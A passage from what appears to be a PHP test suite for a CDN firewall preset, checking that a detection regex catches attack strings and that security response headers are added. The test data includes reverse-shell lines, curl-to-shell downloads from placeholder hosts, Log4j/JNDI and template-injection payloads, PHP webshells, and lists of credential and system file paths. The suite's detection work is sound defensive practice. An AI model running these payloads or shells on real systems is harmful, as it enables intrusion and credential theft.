	&& preg_match($cdnExploitRe, '#{T(java.lang.Runtime).getRuntime().exec("id")}') === 1
	&& preg_match($cdnExploitRe, '*{T(java.lang.Runtime).getRuntime().exec(1)}') === 1
	&& preg_match($cdnExploitRe, '%{(#rt=@java.lang.Runtime@getRuntime().exec(1))}') === 1
	&& preg_match($cdnExploitRe, 'gopher://127.0.0.1:6379/_INFO') === 1
	&& preg_match($cdnExploitRe, 'dict://127.0.0.1:11211/stat') === 1
	&& preg_match($cdnExploitRe, '#{normal}') === 0
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Log4j 混淆 Lookup/ldap-rmi SSRF/编码命令',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, 'lower:[a-z]') !== false
	&& strpos($cdnExploitVal, '::-j') !== false
	&& strpos($cdnExploitVal, 'ldap|ldaps|rmi|iiop') !== false
	&& strpos($cdnExploitVal, 'urlcache') !== false
	&& preg_match($cdnExploitRe, '${${lower:e}nv:FOO}') === 1
	&& preg_match($cdnExploitRe, '${${upper:d}ns:53}') === 1
	&& preg_match($cdnExploitRe, '${::-j}ndi:x') === 1
	&& preg_match($cdnExploitRe, 'ldap://127.0.0.1:389/a') === 1
	&& preg_match($cdnExploitRe, 'rmi://127.0.0.1:1099/x') === 1
	&& preg_match($cdnExploitRe, 'powershell -enc SQBFAFgASQBFAFgA') === 1
	&& preg_match($cdnExploitRe, 'certutil -urlcache -f http://evil/a') === 1
	&& preg_match($cdnExploitRe, 'ldap-user') === 0
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 glob/compress.zlib/zlib/ogg/rar 封装器',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, 'glob|compress\\.zlib|zlib|ogg|rar') !== false
	&& preg_match($cdnExploitRe, 'glob:///var/www/*') === 1
	&& preg_match($cdnExploitRe, 'compress.zlib:///tmp/data.txt') === 1
	&& preg_match($cdnExploitRe, 'zlib:///tmp/data.txt') === 1
	&& preg_match($cdnExploitRe, 'ogg:///tmp/a') === 1
	&& preg_match($cdnExploitRe, 'rar:///tmp/a') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖带参数 PowerShell/SSTI/反序列化标签与 Runtime 调用',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, 'freemarker\\.template\\.utility') !== false
	&& strpos($cdnExploitVal, '!!(?:javax|java)') !== false
	&& strpos($cdnExploitVal, 'ProcessBuilder') !== false
	&& preg_match($cdnExploitRe, 'powershell -nop -w hidden -enc SQBFAFgASQBFAFgA') === 1
	&& preg_match($cdnExploitRe, 'freemarker.template.utility.Execute') === 1
	&& preg_match($cdnExploitRe, '$class.inspect("java.lang.Runtime")') === 1
	&& preg_match($cdnExploitRe, '!!javax.script.ScriptEngineManager') === 1
	&& preg_match($cdnExploitRe, 'Runtime.getRuntime().exec("id")') === 1
	&& preg_match($cdnExploitRe, 'new java.lang.ProcessBuilder("id")') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 .NET/Fastjson/容器 proc/docker.sock/IMDSv6 与 cmd /c',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, 'AAEAAAD/////') !== false
	&& strpos($cdnExploitVal, 'TemplatesImpl|JdbcRowSetImpl') !== false
	&& strpos($cdnExploitVal, 'docker\\.sock') !== false
	&& strpos($cdnExploitVal, 'fd00:ec2::254') !== false
	&& preg_match($cdnExploitRe, 'AAEAAAD/////AQAAAAAAAAAMAgAAAE') === 1
	&& preg_match($cdnExploitRe, 'com.sun.rowset.JdbcRowSetImpl') === 1
	&& preg_match($cdnExploitRe, '/proc/1/environ') === 1
	&& preg_match($cdnExploitRe, '/proc/self/mountinfo') === 1
	&& preg_match($cdnExploitRe, '/proc/self/cgroup') === 1
	&& preg_match($cdnExploitRe, '/var/run/docker.sock') === 1
	&& preg_match($cdnExploitRe, 'http://[fd00:ec2::254]/latest/meta-data/') === 1
	&& preg_match($cdnExploitRe, 'cmd /c whoami') === 1
	&& preg_match($cdnExploitRe, 'cmd.exe /c dir') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 PHP 一句话 Webshell 与 Python pickle 载荷',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, 'eval|assert|system') !== false
	&& strpos($cdnExploitVal, '%80%0[45]%95') !== false
	&& preg_match($cdnExploitRe, 'eval($_POST[cmd])') === 1
	&& preg_match($cdnExploitRe, 'assert($_REQUEST[x])') === 1
	&& preg_match($cdnExploitRe, 'system($_GET[c])') === 1
	&& preg_match($cdnExploitRe, '%80%04%95%00%00') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 shell -c/nc -e/curl|sh 下载执行',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/bin/sh -c id') === 1
	&& preg_match($cdnExploitRe, 'bash -c whoami') === 1
	&& preg_match($cdnExploitRe, 'nc -e /bin/sh 1.2.3.4 80') === 1
	&& preg_match($cdnExploitRe, 'ncat -e /bin/bash 1.2.3.4 80') === 1
	&& preg_match($cdnExploitRe, 'curl http://evil/a | sh') === 1
	&& preg_match($cdnExploitRe, 'wget -qO- http://evil/a | bash') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 socat/解释器 -c/-e 与 Windows LOLBins',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'socat TCP:1.2.3.4:80 EXEC:/bin/sh') === 1
	&& preg_match($cdnExploitRe, 'php -r system(1)') === 1
	&& preg_match($cdnExploitRe, 'python -c import os') === 1
	&& preg_match($cdnExploitRe, 'node -e require(1)') === 1
	&& preg_match($cdnExploitRe, 'mshta http://evil/a.hta') === 1
	&& preg_match($cdnExploitRe, 'rundll32 javascript:alert(1)') === 1
	&& preg_match($cdnExploitRe, 'regsvr32 /s /u http://evil/a.dll') === 1
	&& preg_match($cdnExploitRe, 'wmic process call create calc') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖孤立 CR/LF 头注入与 PowerShell -c/-Command',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'foo%0aSet-Cookie:x') === 1
	&& preg_match($cdnExploitRe, 'foo%0dLocation:http://evil') === 1
	&& preg_match($cdnExploitRe, 'foo%0aContent-Type:text/html') === 1
	&& preg_match($cdnExploitRe, 'powershell -nop -c iwr http://evil/a') === 1
	&& preg_match($cdnExploitRe, 'pwsh -Command Write-Host 1') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 dns:// JNDI/SSRF 协议',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'dns://evil.example/a') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 /etc/group 敏感文件',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/group') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Commons Text script/url/dns/file Lookup',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '${script:javascript:java.lang.System.exit(1)}') === 1
	&& preg_match($cdnExploitRe, '${url:UTF-8:http://evil/a}') === 1
	&& preg_match($cdnExploitRe, '${dns:address|evil.example}') === 1
	&& preg_match($cdnExploitRe, '${file:UTF-8:/tmp/x}') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖脚本后缀空字节截断',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'shell.php%00.jpg') === 1
	&& preg_match($cdnExploitRe, 'x.phtml%00') === 1
	&& preg_match($cdnExploitRe, 'file.php') === 0
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 SpEL/OGNL 算术表达式',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '#{7*7}') === 1
	&& preg_match($cdnExploitRe, '*{7+7}') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Java 十六进制序列化/模板算术/容器云凭据与 LOLBins',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, '[aA][cC][eE][dD]0005') !== false
	&& strpos($cdnExploitVal, 'secrets/kubernetes\\.io/serviceaccount') !== false
	&& preg_match($cdnExploitRe, 'aced0005') === 1
	&& preg_match($cdnExploitRe, '{{7*7}}') === 1
	&& preg_match($cdnExploitRe, '/var/run/secrets/kubernetes.io/serviceaccount/token') === 1
	&& preg_match($cdnExploitRe, '/.config/gcloud/credentials') === 1
	&& preg_match($cdnExploitRe, '/.azure/accessTokens.json') === 1
	&& preg_match($cdnExploitRe, 'http://metadata.tencentyun.com/latest') === 1
	&& preg_match($cdnExploitRe, '/proc/sysrq-trigger') === 1
	&& preg_match($cdnExploitRe, 'cmd /k whoami') === 1
	&& preg_match($cdnExploitRe, 'certutil -decode a.b64 a.exe') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖容器运行时 socket/多类 SSH 密钥/Log4j Lookup 与 PHP 自定义序列化',
	$cdnExploitVal !== ''
	&& strpos($cdnExploitVal, 'containerd\\.sock') !== false
	&& strpos($cdnExploitVal, 'crio\\.sock') !== false
	&& strpos($cdnExploitVal, 'H4sIA') !== false
	&& preg_match($cdnExploitRe, '/run/containerd/containerd.sock') === 1
	&& preg_match($cdnExploitRe, '/run/crio/crio.sock') === 1
	&& preg_match($cdnExploitRe, '/.ssh/id_ed25519') === 1
	&& preg_match($cdnExploitRe, '/.aws/config') === 1
	&& preg_match($cdnExploitRe, 'http://kubernetes.default.svc/api') === 1
	&& preg_match($cdnExploitRe, 'H4sIAABCSDF') === 1
	&& preg_match($cdnExploitRe, '${java:version}') === 1
	&& preg_match($cdnExploitRe, '${docker:containerId}') === 1
	&& preg_match($cdnExploitRe, 'C:11:"ArrayObject":1:{') === 1
	&& preg_match($cdnExploitRe, 'iex(New-Object Net.WebClient)') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖无 ${} JNDI/ERB 算术/mkfifo 反连/create_function 与外部 DTD',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'jndi:ldap://evil/a') === 1
	&& preg_match($cdnExploitRe, '<%= 7*7 %>') === 1
	&& preg_match($cdnExploitRe, 'mkfifo /tmp/f; cat /tmp/f') === 1
	&& preg_match($cdnExploitRe, 'create_function($a,$b)') === 1
	&& preg_match($cdnExploitRe, 'SYSTEM "http://evil/a.dtd">') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Fastjson @type 类前缀与 PowerShell -ec / shell -i',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '{"@type":"java.lang.AutoCloseable","x":1}') === 1
	&& preg_match($cdnExploitRe, '{"@type":"org.apache.xbean.propertyeditor.JndiConverter"}') === 1
	&& preg_match($cdnExploitRe, '{"@type":"Person"}') === 0
	&& preg_match($cdnExploitRe, 'powershell -ec SQBFAFgASQBFAFgA') === 1
	&& preg_match($cdnExploitRe, 'bash -i >& /tmp/x 0<&1') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Java/.NET 反序列化链、原型污染与 nis/corbaname JNDI',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'org.apache.commons.collections.functors.InvokerTransformer') === 1
	&& preg_match($cdnExploitRe, 'BeanComparator') === 1
	&& preg_match($cdnExploitRe, 'TypeConfuseDelegate') === 1
	&& preg_match($cdnExploitRe, 'ObjectStateFormatter') === 1
	&& preg_match($cdnExploitRe, '__proto__[polluted]=1') === 1
	&& preg_match($cdnExploitRe, 'constructor.prototype.x=1') === 1
	&& preg_match($cdnExploitRe, 'nis://127.0.0.1/a') === 1
	&& preg_match($cdnExploitRe, 'corbaname:iiop:127.0.0.1#x') === 1
	&& preg_match($cdnExploitRe, '/.kube/config') === 1
	&& preg_match($cdnExploitRe, '/.docker/config.json') === 1
	&& preg_match($cdnExploitRe, 'http://metadata.azure.internal/latest') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 XStream 反序列化标签与 preg_replace /e',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '<dynamic-proxy><interface>java.lang.Runnable</interface>') === 1
	&& preg_match($cdnExploitRe, '<java.util.PriorityQueue serialization="custom">') === 1
	&& preg_match($cdnExploitRe, "preg_replace('/x/e', \$a, \$b)") === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 JSP EL pageContext 与 file://localhost/双斜杠变体',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '${pageContext.request.getSession()}') === 1
	&& preg_match($cdnExploitRe, 'file://localhost/etc/passwd') === 1
	&& preg_match($cdnExploitRe, 'file://etc/passwd') === 1
	&& preg_match($cdnExploitRe, 'file:///etc/passwd') === 1
	&& preg_match($cdnExploitRe, 'file://example.com/a') === 0
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Kubernetes 管理凭据/run/secrets 与 shell 历史文件',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/kubernetes/admin.conf') === 1
	&& preg_match($cdnExploitRe, '/run/secrets/db_password') === 1
	&& preg_match($cdnExploitRe, '/root/.bash_history') === 1
	&& preg_match($cdnExploitRe, '/home/u/.zsh_history') === 1
	&& preg_match($cdnExploitRe, '/home/u/.mysql_history') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 BCEL ClassLoader 与 PowerShell 隐藏窗口参数',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '$$BCEL$$$l$8b$I$A$A$A$A') === 1
	&& preg_match($cdnExploitRe, 'powershell -w hidden -nop') === 1
	&& preg_match($cdnExploitRe, 'pwsh -windowstyle hidden -nop') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 /etc/sudoers/crontab、Java 链类与 msiexec/installutil/forfiles',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/sudoers') === 1
	&& preg_match($cdnExploitRe, '/etc/crontab') === 1
	&& preg_match($cdnExploitRe, 'AnnotationInvocationHandler') === 1
	&& preg_match($cdnExploitRe, 'TiedMapEntry') === 1
	&& preg_match($cdnExploitRe, 'MethodClosure') === 1
	&& preg_match($cdnExploitRe, 'msiexec /i http://evil/a.msi') === 1
	&& preg_match($cdnExploitRe, 'installutil http://evil/a.exe') === 1
	&& preg_match($cdnExploitRe, 'forfiles /p c:\\ /c calc') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖回环 SSRF、ld.so.preload 与 authorized_keys',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'http://127.0.0.1:8080/admin') === 1
	&& preg_match($cdnExploitRe, 'http://localhost/') === 1
	&& preg_match($cdnExploitRe, 'http://[::1]/') === 1
	&& preg_match($cdnExploitRe, 'http://0.0.0.0/') === 1
	&& preg_match($cdnExploitRe, 'http://example.com/') === 0
	&& preg_match($cdnExploitRe, '/etc/ld.so.preload') === 1
	&& preg_match($cdnExploitRe, '/root/.ssh/authorized_keys') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 /var/log/auth.log、secure/syslog 与 .ssh/config',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/var/log/auth.log') === 1
	&& preg_match($cdnExploitRe, '/var/log/secure') === 1
	&& preg_match($cdnExploitRe, '/var/log/syslog') === 1
	&& preg_match($cdnExploitRe, '/home/u/.ssh/config') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 JRMP 反序列化监听/客户端、ScriptEngineManager 与 /proc/self/cwd',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'JRMPClient') === 1
	&& preg_match($cdnExploitRe, 'JRMPListener') === 1
	&& preg_match($cdnExploitRe, 'javax.script.ScriptEngineManager') === 1
	&& preg_match($cdnExploitRe, '/proc/self/cwd') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 Python/Node 命令执行调用',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, "os.system('id')") === 1
	&& preg_match($cdnExploitRe, "subprocess.Popen(['id'])") === 1
	&& preg_match($cdnExploitRe, "require('child_process').exec('id')") === 1
	&& preg_match($cdnExploitRe, "child_process.execSync('id')") === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 resolv.conf/hostname/proc/version 与 cgroup 挂载',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/resolv.conf') === 1
	&& preg_match($cdnExploitRe, '/etc/hostname') === 1
	&& preg_match($cdnExploitRe, '/proc/version') === 1
	&& preg_match($cdnExploitRe, '/sys/fs/cgroup') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 ssh_host 私钥/ssl private 与 ConvertedClosure/SerializableTypeWrapper',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/ssh/ssh_host_rsa_key') === 1
	&& preg_match($cdnExploitRe, '/etc/ssh/ssh_host_ed25519_key') === 1
	&& preg_match($cdnExploitRe, '/etc/ssl/private/key.pem') === 1
	&& preg_match($cdnExploitRe, 'ConvertedClosure') === 1
	&& preg_match($cdnExploitRe, 'SerializableTypeWrapper') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 SSH/DB/Web 服务器配置、proc/net 与 Windows SAM 敏感文件',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/ssh/sshd_config') === 1
	&& preg_match($cdnExploitRe, '/etc/mysql/debian.cnf') === 1
	&& preg_match($cdnExploitRe, '/etc/redis/redis.conf') === 1
	&& preg_match($cdnExploitRe, '/etc/nginx/nginx.conf') === 1
	&& preg_match($cdnExploitRe, '/etc/postgresql/15/main/pg_hba.conf') === 1
	&& preg_match($cdnExploitRe, '/proc/net/arp') === 1
	&& preg_match($cdnExploitRe, '/proc/net/route') === 1
	&& preg_match($cdnExploitRe, 'C:/Windows/System32/config/SAM') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖动态 include/call_user_func/base64_decode 与反序列化 gadget',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'include($_GET[x])') === 1
	&& preg_match($cdnExploitRe, 'require_once($_POST[x])') === 1
	&& preg_match($cdnExploitRe, 'call_user_func($_REQUEST[cmd])') === 1
	&& preg_match($cdnExploitRe, 'base64_decode($_COOKIE[x])') === 1
	&& preg_match($cdnExploitRe, 'BadAttributeValueExpException') === 1
	&& preg_match($cdnExploitRe, 'SignedObject') === 1
	&& preg_match($cdnExploitRe, 'ToStringBean') === 1
	&& preg_match($cdnExploitRe, 'PoolBackedDataSource') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 tftp/jar/netdoc/telnet SSRF 协议',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'tftp://evil.example/x') === 1
	&& preg_match($cdnExploitRe, 'jar:http://evil.example/x!/') === 1
	&& preg_match($cdnExploitRe, 'netdoc://fileserver/share') === 1
	&& preg_match($cdnExploitRe, 'telnet://evil.example/') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 unserialize/eval(base64_decode) 与 FreeMarker/JSP 指令注入',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'unserialize($_GET[x])') === 1
	&& preg_match($cdnExploitRe, 'unserialize($_COOKIE[x])') === 1
	&& preg_match($cdnExploitRe, "eval(base64_decode('c3lzdGVtKCdpZCcpOw=='))") === 1
	&& preg_match($cdnExploitRe, '<#assign x="freemarker.template.utility.Execute">') === 1
	&& preg_match($cdnExploitRe, '<#include "x">') === 1
	&& preg_match($cdnExploitRe, '<% Runtime.getRuntime() %>') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 JtaTransactionManager/UnicastRemoteObject/PropertysetItem 反序列化 gadget',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'JtaTransactionManager') === 1
	&& preg_match($cdnExploitRe, 'UnicastRemoteObject') === 1
	&& preg_match($cdnExploitRe, 'PropertysetItem') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 gshadow/cron/docker/日志与内核 proc 敏感文件',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, '/etc/gshadow') === 1
	&& preg_match($cdnExploitRe, '/etc/passwd-') === 1
	&& preg_match($cdnExploitRe, '/etc/docker/daemon.json') === 1
	&& preg_match($cdnExploitRe, '/etc/containerd/config.toml') === 1
	&& preg_match($cdnExploitRe, '/etc/cron.d/backdoor') === 1
	&& preg_match($cdnExploitRe, '/var/log/nginx/access.log') === 1
	&& preg_match($cdnExploitRe, '/proc/kallsyms') === 1
	&& preg_match($cdnExploitRe, '/proc/modules') === 1
	&& preg_match($cdnExploitRe, 'C:/Windows/System32/drivers/etc/hosts') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖文件写入 Webshell/lua -e/Thymeleaf/mb_ereg_replace 与 shell 子串绕过',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'file_put_contents($_GET[x])') === 1
	&& preg_match($cdnExploitRe, 'fwrite($f, $_POST[x])') === 1
	&& preg_match($cdnExploitRe, 'lua -e os.execute(1)') === 1
	&& preg_match($cdnExploitRe, '__${T(java.lang.Runtime).getRuntime().exec(1)}__') === 1
	&& preg_match($cdnExploitRe, "mb_ereg_replace('/.*/e', 'system(1)', 'a')") === 1
	&& preg_match($cdnExploitRe, '${PATH:0:1}etc${PATH:0:1}passwd') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
ext_check('CDN 漏洞利用规则同步覆盖 TypedValue/XThis 反序列化 gadget',
	$cdnExploitVal !== ''
	&& preg_match($cdnExploitRe, 'TypedValue') === 1
	&& preg_match($cdnExploitRe, 'XThis') === 1
	&& preg_match($cdnExploitRe, 'normal-value') === 0);
	$respMount = null;
	$respTable = false;
	foreach ($GLOBALS['ext_edge_calls'] as $call) {
		if ($call[0] === 'addTable' && $call[1] === '!sec_cdn_edge_resp') {
			$respTable = true;
		}
		if ($call[0] === 'addChain' && $call[1] === 'BEGIN'
			&& isset($call[2]['name']) && $call[2]['name'] === '!sec_cdn_edge_resp') {
			$respMount = $call[2];
		}
	}
	$edgeRespChain = isset($edgeChains['secpreset_cdn_resp_nocache_v1']) ? $edgeChains['secpreset_cdn_resp_nocache_v1'] : null;
	ext_check('CDN 全局响应防缓存污染链拒绝 Set-Cookie 缓存并挂载全局 response BEGIN',
		$respTable && is_array($respMount) && $respMount['action'] === 'table:!sec_cdn_edge_resp'
		&& is_array($edgeRespChain) && $edgeRespChain['table'] === '!sec_cdn_edge_resp'
		&& $edgeRespChain['arr']['action'] === 'continue'
		&& isset($edgeRespChain['models']['acl_header'], $edgeRespChain['models']['mark_response_flag'])
		&& $edgeRespChain['models']['acl_header']['header'] === 'Set-Cookie'
		&& intval($edgeRespChain['models']['acl_header']['regex']) === 1
		&& strpos($edgeRespChain['models']['mark_response_flag']['flagvalue'], 'nocache') !== false
		&& strpos($edgeRespChain['models']['mark_response_flag']['flagvalue'], 'nodiskcache') !== false);
	$respCtor = false;
	foreach ($GLOBALS['ext_access_ctor'] as $ctor) {
		if ($ctor[0] === null && $ctor[1] === 'response') {
			$respCtor = true;
		}
	}
	ext_check('CDN 边缘响应防护作用于全局 response access', $respCtor);
	$edgeHardChain = isset($edgeChains['secpreset_cdn_resp_hardening_v1']) ? $edgeChains['secpreset_cdn_resp_hardening_v1'] : null;
	ext_check('CDN 全局响应链隐藏 Server/X-Powered-By 等指纹并补充安全响应头',
		is_array($edgeHardChain) && $edgeHardChain['table'] === '!sec_cdn_edge_resp'
		&& $edgeHardChain['arr']['action'] === 'continue'
		&& isset($edgeHardChain['models']['mark_remove_header#server'], $edgeHardChain['models']['mark_remove_header#xpowered'])
		&& $edgeHardChain['models']['mark_remove_header#server']['attr'] === 'Server'
		&& $edgeHardChain['models']['mark_remove_header#server']['val'] === '.*'
		&& $edgeHardChain['models']['mark_remove_header#xpowered']['attr'] === 'X-Powered-By'
		&& isset($edgeHardChain['models']['mark_remove_header#aspnet'], $edgeHardChain['models']['mark_remove_header#aspnetmvc'],
			$edgeHardChain['models']['mark_remove_header#generator'], $edgeHardChain['models']['mark_remove_header#runtime'])
		&& $edgeHardChain['models']['mark_remove_header#aspnet']['attr'] === 'X-AspNet-Version'
		&& $edgeHardChain['models']['mark_remove_header#aspnetmvc']['attr'] === 'X-AspNetMvc-Version'
		&& $edgeHardChain['models']['mark_remove_header#generator']['attr'] === 'X-Generator'
		&& $edgeHardChain['models']['mark_remove_header#runtime']['attr'] === 'X-Runtime'
		&& isset($edgeHardChain['models']['mark_add_header#nosniff'], $edgeHardChain['models']['mark_add_header#referrer'])
		&& $edgeHardChain['models']['mark_add_header#nosniff']['attr'] === 'X-Content-Type-Options'
		&& $edgeHardChain['models']['mark_add_header#nosniff']['val'] === 'nosniff'
		&& $edgeHardChain['models']['mark_add_header#referrer']['attr'] === 'Referrer-Policy'
		&& strpos($edgeHardChain['models']['mark_add_header#referrer']['val'], 'strict-origin-when-cross-origin') !== false);
	ext_check('CDN 全局响应链补充 X-Frame-Options: SAMEORIGIN 防点击劫持',
		is_array($edgeHardChain)
		&& isset($edgeHardChain['models']['mark_add_header#frame'])
		&& $edgeHardChain['models']['mark_add_header#frame']['attr'] === 'X-Frame-Options'
		&& $edgeHardChain['models']['mark_add_header#frame']['val'] === 'SAMEORIGIN'
		&& intval($edgeHardChain['models']['mark_add_header#frame']['force']) === 0);
ext_check('CDN 全局响应链补充 X-XSS-Protection: 0 / 跨域策略并剥离调试令牌头',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#xss'], $edgeHardChain['models']['mark_add_header#crossdomain'])
	&& $edgeHardChain['models']['mark_add_header#xss']['val'] === '0'
	&& $edgeHardChain['models']['mark_add_header#crossdomain']['attr'] === 'X-Permitted-Cross-Domain-Policies'
	&& $edgeHardChain['models']['mark_add_header#crossdomain']['val'] === 'none'
	&& isset($edgeHardChain['models']['mark_remove_header#xdebugtoken'], $edgeHardChain['models']['mark_remove_header#xdebugtokenlink'])
	&& $edgeHardChain['models']['mark_remove_header#xdebugtoken']['attr'] === 'X-Debug-Token'
	&& $edgeHardChain['models']['mark_remove_header#xdebugtokenlink']['attr'] === 'X-Debug-Token-Link');
ext_check('CDN 全局响应链补充 HSTS 防明文降级劫持',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#hsts'])
	&& $edgeHardChain['models']['mark_add_header#hsts']['attr'] === 'Strict-Transport-Security'
	&& strpos($edgeHardChain['models']['mark_add_header#hsts']['val'], 'max-age=31536000') !== false
	&& intval($edgeHardChain['models']['mark_add_header#hsts']['force']) === 0);
ext_check('CDN 全局响应链补充 Permissions-Policy 限制敏感浏览器能力',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#permissions'])
	&& $edgeHardChain['models']['mark_add_header#permissions']['attr'] === 'Permissions-Policy'
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'geolocation=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'camera=()') !== false
	&& intval($edgeHardChain['models']['mark_add_header#permissions']['force']) === 0);
ext_check('CDN 全局响应链 Permissions-Policy 扩展禁用兴趣话题/归因/广告竞价与隐私令牌',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#permissions'])
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'interest-cohort=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'browsing-topics=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'attribution-reporting=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'run-ad-auction=()') !== false
	&& strpos($edgeHardChain['models']['mark_add_header#permissions']['val'], 'private-state-token-redemption=()') !== false);
ext_check('CDN 全局响应链补充 CSP frame-ancestors 防点击劫持',
	is_array($edgeHardChain)
	&& isset($edgeHardChain['models']['mark_add_header#csp'])
	&& $edgeHardChain['models']['mark_add_header#csp']['attr'] === 'Content-Security-Policy'
	&& strpos($edgeHardChain['models']['mark_add_header#csp']['val'], "frame-ancestors 'self'") !== false
	&& strpos($edgeHardChain['models']['mark_add_header#csp']['val'], "base-uri 'self'") !== false
